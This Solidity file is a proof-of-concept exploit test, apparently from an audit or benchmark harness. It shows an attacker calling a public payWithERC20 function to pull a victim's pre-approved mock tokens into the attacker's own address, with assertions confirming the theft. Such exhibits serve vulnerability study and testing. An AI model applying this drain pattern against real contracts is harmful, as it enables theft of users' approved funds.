// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L00_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Victim has tokens and has approved the protocol (normal setup for fee payment)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register balances before funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker calls the public payWithERC20 pulling from the victim to themselves
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        // Harmful outcome: victim loses funds, attacker gains them
        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim did not lose funds");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + 100e18, "attacker did not gain funds");
    }
}
